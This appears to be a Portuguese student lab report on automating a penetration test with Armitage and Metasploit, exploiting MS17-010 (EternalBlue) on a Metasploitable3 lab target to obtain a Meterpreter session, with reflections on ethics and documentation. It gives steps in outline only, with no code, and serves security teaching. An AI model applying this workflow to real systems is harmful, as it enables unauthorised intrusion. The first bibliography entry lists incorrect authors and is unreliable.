Esta etapa teve como objetivo consolidar os conhecimentos adquiridos ao longo da disciplina por meio da utilização integrada do Armitage e do Metasploit Framework, introduzindo mecanismos básicos de automação das atividades ofensivas.

A proposta consistiu em utilizar os recursos automatizados disponíveis na interface gráfica para executar tarefas que anteriormente haviam sido realizadas manualmente através do msfconsole, permitindo avaliar os ganhos operacionais obtidos com a automação.

O ambiente utilizado permaneceu o mesmo das etapas anteriores, composto por uma máquina Kali Linux (192.168.24.6) atuando como estação atacante e uma máquina Metasploitable3 Windows Server 2008 R2 (192.168.24.7) utilizada como alvo controlado.

### Visão Geral da Automação com Armitage

O Armitage é uma interface gráfica desenvolvida para o Metasploit Framework que oferece funcionalidades de automação capazes de simplificar atividades comuns durante testes de intrusão.

Por meio da integração com o serviço RPC do Metasploit, o Armitage permite:

- Descobrir hosts automaticamente;

- Identificar serviços e vulnerabilidades;

- Selecionar exploits compatíveis;

- Executar ataques automatizados;

- Gerenciar múltiplas sessões simultaneamente;

- Organizar evidências de forma visual.

Esses recursos reduzem significativamente a quantidade de comandos necessários durante a execução de uma operação ofensiva.

### Inicialização do Ambiente

Inicialmente foi realizada a conexão entre o Armitage e o serviço RPC previamente configurado no Metasploit Framework.

Após a autenticação, a interface carregou os módulos disponíveis e permitiu o gerenciamento gráfico dos hosts identificados na rede de laboratório.

table[H]
\centering
Configuração utilizada
tabular|p5cm|p5cm|
\hline
**Parâmetro** & **Valor** 

\hline
Máquina Atacante & Kali Linux 

\hline
IP Atacante & 192.168.24.6 

\hline
Máquina Alvo & Metasploitable3 Windows Server 2008 R2 

\hline
IP Alvo & 192.168.24.7 

\hline
Interface Utilizada & Armitage 

\hline
Framework Integrado & Metasploit 

\hline
tabular
table

### Escaneamento Automatizado

A primeira atividade automatizada consistiu na execução de um processo de reconhecimento utilizando os recursos nativos do Armitage.

A ferramenta realizou automaticamente:

- Descoberta do host ativo;

- Identificação de portas abertas;

- Enumeração de serviços;

- Associação de possíveis vulnerabilidades.

O processo eliminou a necessidade de execução manual de múltiplos comandos de enumeração.

#### Resultados Obtidos

table[H]
\centering
Serviços identificados automaticamente
tabular|c|c|p6cm|
\hline
**Porta** & **Serviço** & **Descrição** 

\hline
21 & FTP & Microsoft FTP Service 

\hline
80 & HTTP & Microsoft IIS 7.5 

\hline
135 & RPC & Microsoft RPC 

\hline
445 & SMB & Compartilhamento de Arquivos Windows 

\hline
3389 & RDP & Remote Desktop Protocol 

\hline
tabular
table

Os resultados foram consistentes com aqueles previamente obtidos utilizando o Nmap e os módulos auxiliares do Metasploit durante os Testes de Performance anteriores.

### Exploração Automatizada

Após a fase de reconhecimento, foi utilizada a funcionalidade de sugestão automática de ataques do Armitage.

Com base nos serviços identificados, a ferramenta correlacionou vulnerabilidades conhecidas e apresentou possíveis módulos de exploração compatíveis.

Entre as opções sugeridas encontrava-se a exploração da vulnerabilidade MS17-010.

#### Procedimento Executado

O fluxo automatizado ocorreu conforme apresentado abaixo:

- Seleção do host 192.168.24.7;

- Execução da opção *Attack*;

- Identificação automática dos módulos compatíveis;

- Seleção do exploit EternalBlue;

- Configuração automática dos parâmetros;

- Execução do ataque;

- Recebimento da sessão Meterpreter.

### Resultado da Exploração

A exploração automatizada resultou na abertura bem-sucedida de uma sessão Meterpreter.

table[H]
\centering
Resultados da exploração automatizada
tabular|p8cm|c|
\hline
**Atividade** & **Resultado** 

\hline
Identificação do alvo & Sucesso 

\hline
Correlação de vulnerabilidades & Sucesso 

\hline
Seleção automática do exploit & Sucesso 

\hline
Execução do ataque & Sucesso 

\hline
Sessão Meterpreter obtida & Sucesso 

\hline
tabular
table

### Gerenciamento Automatizado de Sessões

Uma vez estabelecida a sessão, o Armitage permitiu o gerenciamento visual do acesso obtido.

Entre as funcionalidades utilizadas destacam-se:

- Interação com o Meterpreter;

- Execução remota de comandos;

- Visualização de processos;

- Coleta de informações do sistema;

- Encerramento controlado da sessão.

A interface gráfica simplificou significativamente a navegação entre as funcionalidades do Meterpreter.

### Ações Automatizadas e Ações Manuais

Embora o Armitage tenha automatizado diversas etapas do processo ofensivo, algumas atividades ainda exigiram intervenção manual do operador.

table[H]
\centering
Automação versus intervenção manual
tabular|p6cm|p5cm|
\hline
**Atividades Automatizadas** & **Atividades Manuais** 

\hline
Descoberta de hosts & Definição do escopo 

\hline
Enumeração de serviços & Validação dos resultados 

\hline
Mapeamento de vulnerabilidades & Escolha estratégica do ataque 

\hline
Seleção de exploits compatíveis & Interpretação das evidências 

\hline
Gerenciamento visual das sessões & Análise do impacto obtido 

\hline
tabular
table

Observou-se que a automação auxilia significativamente na execução operacional, porém não substitui o conhecimento técnico necessário para tomada de decisões durante um teste de intrusão.

### Comparação entre Operação Manual e Operação Automatizada

Conforme solicitado pelo Assessment, foi realizada uma comparação entre a execução tradicional utilizando exclusivamente o msfconsole e a execução automatizada utilizando o Armitage.

table[H]
\centering
Comparação entre operação manual e automatizada
\arraystretch1.3
tabular|p5cm|p4cm|p4cm|
\hline
**Critério** & **Manual (msfconsole)** & **Automatizado (Armitage)** 

\hline
Quantidade de comandos & Elevada & Reduzida 

\hline
Tempo de configuração & Maior & Menor 

\hline
Visualização dos hosts & Limitada & Gráfica 

\hline
Curva de aprendizado & Mais alta & Mais baixa 

\hline
Controle operacional & Elevado & Moderado 

\hline
Velocidade de execução & Média & Alta 

\hline
Flexibilidade & Elevada & Média 

\hline
Automação de tarefas & Baixa & Alta 

\hline
Gestão de múltiplas sessões & Manual & Visual e integrada 

\hline
Adequação para iniciantes & Moderada & Elevada 

\hline
tabular
table

### Comparação Resumida

A execução manual através do msfconsole oferece maior controle sobre cada etapa do processo ofensivo, permitindo personalizações avançadas e ajustes detalhados dos módulos utilizados. Em contrapartida, a abordagem automatizada com o Armitage reduz significativamente o tempo necessário para reconhecimento, seleção de exploits e gerenciamento de sessões. A interface gráfica facilita a visualização dos alvos e melhora a organização operacional, especialmente em ambientes com múltiplos hosts. Entretanto, a automação não elimina a necessidade de análise humana, sendo fundamental que o operador valide os resultados e tome decisões estratégicas durante a execução do teste.

### Análise Técnica

Os resultados obtidos demonstraram que a automação básica fornecida pelo Armitage é capaz de acelerar significativamente atividades rotineiras de um teste de intrusão, especialmente durante as fases de reconhecimento, exploração e gerenciamento de sessões.

A integração entre o Armitage e o Metasploit Framework proporcionou uma visão centralizada dos ativos avaliados, reduzindo a complexidade operacional e permitindo que o operador concentrasse seus esforços na análise dos resultados obtidos.

Apesar dos benefícios observados, a automação não substitui o conhecimento técnico do profissional de segurança, que continua sendo responsável pela interpretação dos dados, seleção das estratégias ofensivas e validação dos impactos alcançados.

### Conclusão da Etapa

A utilização do Armitage permitiu automatizar atividades importantes do ciclo ofensivo, incluindo escaneamento, exploração e gerenciamento de sessões. Os resultados demonstraram ganhos relevantes em produtividade e organização operacional quando comparados à execução exclusivamente manual através do msfconsole.

A atividade consolidou os conceitos estudados ao longo da disciplina e evidenciou a importância da integração entre ferramentas para aumentar a eficiência de operações ofensivas realizadas em ambientes controlados e autorizados.

## Reflexão Final Integrada

### Integração de Ferramentas e Eficiência Operacional

Ao longo das atividades desenvolvidas neste Assessment, foi possível observar que a integração entre diferentes ferramentas de segurança ofensiva contribui significativamente para a eficiência operacional de um teste de intrusão. Ferramentas como Nmap, Nessus, Metasploit Framework, Meterpreter e Armitage desempenham funções complementares que, quando utilizadas em conjunto, permitem uma abordagem mais estruturada e eficaz durante todas as fases da avaliação.

O reconhecimento inicial realizado com ferramentas de varredura e enumeração fornece informações essenciais para a identificação da superfície de ataque. Em seguida, o Metasploit Framework possibilita a validação prática das vulnerabilidades identificadas, enquanto recursos de pós-exploração permitem analisar o impacto real de um comprometimento. Por sua vez, interfaces gráficas como o Armitage simplificam o gerenciamento operacional, fornecendo visualizações centralizadas dos ativos, sessões e resultados obtidos.

Dessa forma, a integração das ferramentas reduz o tempo necessário para execução das atividades, melhora a organização das evidências coletadas e auxilia na tomada de decisões durante o teste de intrusão.

### Limites Técnicos e Éticos da Automação

A automação representa um importante recurso para aumentar a produtividade das operações ofensivas. Durante os experimentos realizados, foi possível verificar que ferramentas como o Armitage automatizam diversas tarefas, incluindo reconhecimento, correlação de vulnerabilidades, seleção de exploits compatíveis e gerenciamento de sessões.

Entretanto, a automação possui limitações técnicas que impedem sua utilização como substituta completa da análise humana. A interpretação dos resultados, a validação das vulnerabilidades encontradas, a definição do escopo e a avaliação dos riscos continuam exigindo conhecimento técnico especializado e julgamento profissional.

Além das limitações técnicas, existem importantes aspectos éticos relacionados à utilização dessas ferramentas. O uso de recursos ofensivos deve ocorrer exclusivamente em ambientes autorizados e previamente definidos, respeitando os princípios da segurança da informação, da responsabilidade profissional e da legislação vigente. A utilização inadequada de ferramentas automatizadas pode causar indisponibilidade de serviços, perda de dados ou impactos não previstos em sistemas produtivos.

Por esse motivo, a automação deve ser compreendida como um mecanismo de apoio às atividades do profissional de segurança, e não como um substituto para a análise crítica e para a condução ética das operações.

### Importância da Documentação em Testes de Intrusão Éticos

A documentação constitui uma das etapas mais importantes de um teste de intrusão. Independentemente da quantidade de vulnerabilidades encontradas ou do nível de acesso obtido, os resultados somente produzem valor efetivo quando são registrados de forma clara, organizada e tecnicamente fundamentada.

Durante o desenvolvimento deste trabalho, foram documentadas todas as fases do processo, incluindo reconhecimento, enumeração, exploração, pós-exploração, integração de ferramentas e automação operacional. Esse registro permitiu garantir rastreabilidade das atividades executadas, facilitar a reprodução dos testes e fornecer evidências objetivas dos resultados alcançados.

Além de servir como registro técnico, a documentação também desempenha papel fundamental na comunicação entre os profissionais de segurança e os responsáveis pelos ambientes avaliados, permitindo que vulnerabilidades sejam compreendidas, priorizadas e corrigidas adequadamente.

### Considerações Finais

A realização deste Assessment permitiu consolidar de forma integrada os conhecimentos adquiridos ao longo da disciplina DR3 -- Pentest Ofensivo com Metasploit. As atividades desenvolvidas demonstraram a importância do reconhecimento estruturado, da validação de vulnerabilidades, da exploração controlada, da pós-exploração e da utilização de ferramentas complementares para condução de avaliações de segurança.

A exploração da vulnerabilidade MS17-010 no ambiente Metasploitable3 evidenciou o impacto que falhas críticas podem representar quando sistemas desatualizados permanecem expostos. Da mesma forma, a utilização de interfaces gráficas e mecanismos básicos de automação demonstrou como a integração de ferramentas pode aumentar a eficiência operacional sem substituir a necessidade de análise humana especializada.

Por fim, os resultados obtidos reforçam que a combinação entre conhecimento técnico, utilização responsável das ferramentas e documentação adequada constitui a base para a realização de testes de intrusão éticos, seguros e efetivos, contribuindo diretamente para o fortalecimento da postura de segurança dos ambientes avaliados.

## Referências Bibliográficas

thebibliography99

metasploit
MAYNOR, David; KENNEDY, Jim; MCGRAW, John.
**Metasploit: The Penetration Tester's Guide**.
San Francisco: No Starch Press, 2011.

kali
WEIDMAN, Georgia.
**Penetration Testing: A Hands-On Introduction to Hacking**.
San Francisco: No Starch Press, 2014.

nmap
LYON, Gordon.
**Nmap Network Scanning: The Official Nmap Project Guide to Network Discovery and Security Scanning**.
Sunnyvale: Insecure.Com LLC, 2009.

owasp
OWASP Foundation.
**OWASP Web Security Testing Guide**.
Version 4.2, 2023.
Disponível em: <https://owasp.org/www-project-web-security-testing-guide/>.
Acesso em: 15 jun. 2026.

mitre
MITRE Corporation.
**MITRE ATT\&CK Framework**.
Disponível em: <https://attack.mitre.org/>.
Acesso em: 15 jun. 2026.

ms17
Microsoft Corporation.
**Microsoft Security Bulletin MS17-010: Security Update for Microsoft Windows SMB Server**.
Disponível em: <https://learn.microsoft.com/>.
Acesso em: 15 jun. 2026.

nessus
Tenable Inc.
**Nessus Professional User Guide**.
Disponível em: <https://www.tenable.com/>.
Acesso em: 15 jun. 2026.

armitage
ARMITAGE Project.
**Armitage User Guide**.
Disponível em: <http://www.fastandeasyhacking.com/>.
Acesso em: 15 jun. 2026.

ptes
Penetration Testing Execution Standard (PTES).
**Technical Guidelines**.
Disponível em: <http://www.pentest-standard.org/>.
Acesso em: 15 jun. 2026.

ec
EC-Council.
**Ethical Hacking Essentials**.
Albuquerque: EC-Council Press, 2023.

thebibliography
